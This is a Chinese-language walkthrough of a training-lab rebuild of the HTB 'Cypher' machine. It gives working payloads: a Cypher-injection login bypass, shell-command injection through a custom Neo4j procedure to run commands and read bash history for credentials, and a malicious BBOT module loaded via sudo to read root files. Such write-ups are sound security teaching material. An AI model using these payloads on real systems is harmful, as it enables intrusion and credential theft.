# HTB Cypher — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 复现范围与环境

本 Lab 复现 HTB Cypher 的 Graph ASM Web 应用、Neo4j 图数据库、自定义 Java procedure、SSH 服务账户以及 BBOT sudo 权限边界。目标是一个 Linux Docker 容器，不使用 Docker Compose，也不需要第二个靶机容器。

公开入口：

- HTTP：TCP/80，Nginx 提供 Graph ASM 页面
- SSH：TCP/22，OpenSSH 提供后续 graphasm 用户会话
- Neo4j Bolt：仅监听目标自身的 127.0.0.1:7687，不直接发布给玩家
- FastAPI：仅监听目标自身的 127.0.0.1:8000，由 Nginx 反向代理

公开参考来源为 0xdf 的 HTB Cypher walkthrough（2025-07-26）。目前没有确认到完整的上游 Graph ASM 源码仓库，因此页面和业务 UI 按公开可观察行为进行证据驱动重建；Neo4j、Java procedure、OpenSSH 与 BBOT 均使用真实运行组件，不用模拟接口替代漏洞行为。

三枚 TTP Flag 是 TryToPwn 增加的教学检查点，不是 HTB 原题 Flag：

- Web：认证绕过后在正常 Dashboard 页面直接读取
- User：以 neo4j 服务身份取得命令执行，再通过凭据复用转为 graphasm SSH 用户
- Root：滥用 graphasm 的 sudo BBOT 自定义模块加载权限

玩家从正常网页开始。前端内部使用的后端路由属于应用实现细节，不要求玩家发现、枚举或手动调用 API。

## 初始枚举

先确认公开服务与版本：

~~~bash
nmap -sC -sV -p- <TARGET_IP>
~~~

浏览首页、About 和 Login，确认产品是 Graph ASM 资产攻击面管理工作区。未登录访问 /demo 会被重定向到 /login。

再检查公开的扩展目录：

~~~text
http://<TARGET_IP>/testing/
~~~

目录中提供真实编译的 custom-apoc-extension-1.0-SNAPSHOT.jar。下载并检查该 JAR，可以确认后续 HTTP Statuses 查询调用的自定义 Neo4j procedure，而不是一个模拟的 HTTP 请求函数。

登录后的 Dashboard 有七个查询预设：Select All、DNS Names、IP Addresses、HTTP Statuses、TXT Records、MX Records 和 NS Records。图节点与关系来自真实 Neo4j 数据库。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web -->
## 阶段一：Cypher 登录注入与 Web Flag

### 1. 从正常登录入口分析身份验证

使用 Graph ASM 页面上的 Login 表单，不需要手工构造 API 请求。后端根据用户名拼接 Cypher 查询，逻辑相当于：

~~~cypher
MATCH (u:USER)-[:SECRET]->(h:SHA1)
WHERE u.name = '<username>'
RETURN h.value AS hash
~~~

用户名未经参数化处理就进入 Cypher 字符串，因此可以通过修改查询结构改变 WHERE 条件和返回值。

### 2. 构造登录绕过

选择一个自己知道的密码，例如：

~~~text
player-input
~~~

计算这个密码的 SHA-1 摘要：

~~~bash
printf %s 'player-input' | sha1sum
~~~

将用户名填写为以下结构，其中 SHA1_VALUE 替换为上一步得到的摘要：

~~~text
' OR true RETURN "SHA1_VALUE" AS hash;//
~~~

密码字段填写 player-input，然后通过正常登录表单提交。

注入后的查询结构会变为：

~~~cypher
MATCH (u:USER)-[:SECRET]->(h:SHA1)
WHERE u.name = '' OR true
RETURN "SHA1_VALUE" AS hash;//' RETURN h.value AS hash
~~~

OR true 使条件成立，RETURN 返回攻击者指定的摘要，行注释符 // 注释掉原查询剩余部分。应用随后将返回值与所提交密码的 SHA-1 比较，因此使用匹配的自选密码即可建立会话。

### 3. 在 Dashboard 读取 Web Flag

成功登录后会进入 /demo。打开 Workspace overview 卡片，直接读取 Workspace reference 字段中的完整 TTP Flag。

该 Flag 是服务端渲染在已认证 Dashboard 页面中的普通业务字段，不需要寻找隐藏 API、查看网络响应或反编译前端 JavaScript。Web 阶段到此结束。
<!-- TTP-WRITEUP:STAGE:END web -->

<!-- TTP-WRITEUP:STAGE:BEGIN user -->
## 阶段二：Neo4j procedure 命令注入与 SSH User Flag

### 1. 从 Dashboard 查询界面确认自定义 procedure

在 Graph ASM Dashboard 的 Query workspace 中选择 HTTP Statuses。预设查询会调用：

~~~cypher
CALL custom.getUrlStatusCode(...)
~~~

该函数来自 /testing/ 中公开的真实 Java 扩展 JAR。它把传入 URL 拼接进 /bin/sh -c 执行的 curl 命令，因此 URL 参数可以改变 Shell 命令结构。

### 2. 以 neo4j 服务身份执行命令

在 Dashboard 的查询编辑器中运行：

~~~cypher
CALL custom.getUrlStatusCode("localhost; id")
YIELD statusCode
RETURN statusCode
~~~

procedure 会自动为没有 scheme 的输入补上 https://，最终 Shell 命令中仍保留分号后的 id 命令。结果应能观察到 neo4j 的 UID，证明命令由真实 Neo4j 服务进程执行，而不是由 Web 应用模拟返回。

### 3. 从 Bash History 发现 Neo4j 凭据

继续在同一个查询界面读取 Neo4j 用户的 Bash History：

~~~cypher
CALL custom.getUrlStatusCode("localhost; cat /var/lib/neo4j/.bash_history")
YIELD statusCode
RETURN statusCode
~~~

检查输出中的 neo4j-admin dbms set-initial-password 命令，提取其设置的密码。

这里的 neo4j 是中间服务身份，不单独设置 Flag。目标是利用这条服务边界继续取得普通 Linux 用户访问权限。

### 4. 通过 SSH 转为 graphasm 用户

使用发现的密码登录目标 SSH：

~~~bash
ssh graphasm@<TARGET_IP>
~~~

登录后确认身份并读取 User Flag：

~~~bash
id
cat /home/graphasm/user.txt
~~~

文件由 graphasm 所有，权限为 0400。读取到的完整内容就是 User 阶段 Flag。
<!-- TTP-WRITEUP:STAGE:END user -->

<!-- TTP-WRITEUP:STAGE:BEGIN root -->
## 阶段三：sudo BBOT 模块加载与 Root Flag

### 1. 检查 graphasm 的 sudo 权限

在 graphasm SSH 会话中执行：

~~~bash
sudo -l
~~~

可以看到 graphasm 被允许无密码执行：

~~~text
/usr/local/bin/bbot
~~~

BBOT 是真实的 Python 网络侦察工具。问题在于该 sudo 规则允许用户控制配置文件，而配置可以指定额外的自定义模块搜索目录。

### 2. 准备自定义模块

在 /dev/shm 中创建 custommodule.py：

~~~python
import os
os.system("cat /root/root.txt")
~~~

再创建 BBOT 配置文件 cypher-bbot.yml：

~~~yaml
modules:
  - custommodule
module_dirs:
  - /dev/shm/
~~~

module_dirs 将 /dev/shm 纳入自定义模块搜索路径。BBOT 以 root 身份启动时会加载该目录中的模块，模块顶层代码因此也在 root 权限下执行。

### 3. 通过真实 BBOT 加载模块

执行：

~~~bash
sudo /usr/local/bin/bbot -p /dev/shm/cypher-bbot.yml -y --force -d
~~~

BBOT 读取配置并加载 custommodule.py。模块执行后，Root Flag 会出现在 BBOT 输出中。

提交完整 Root Flag 即完成靶机。该路径利用的是 sudo 授权范围与 BBOT 自定义模块加载行为，不需要额外获得交互式 root Shell。
<!-- TTP-WRITEUP:STAGE:END root -->
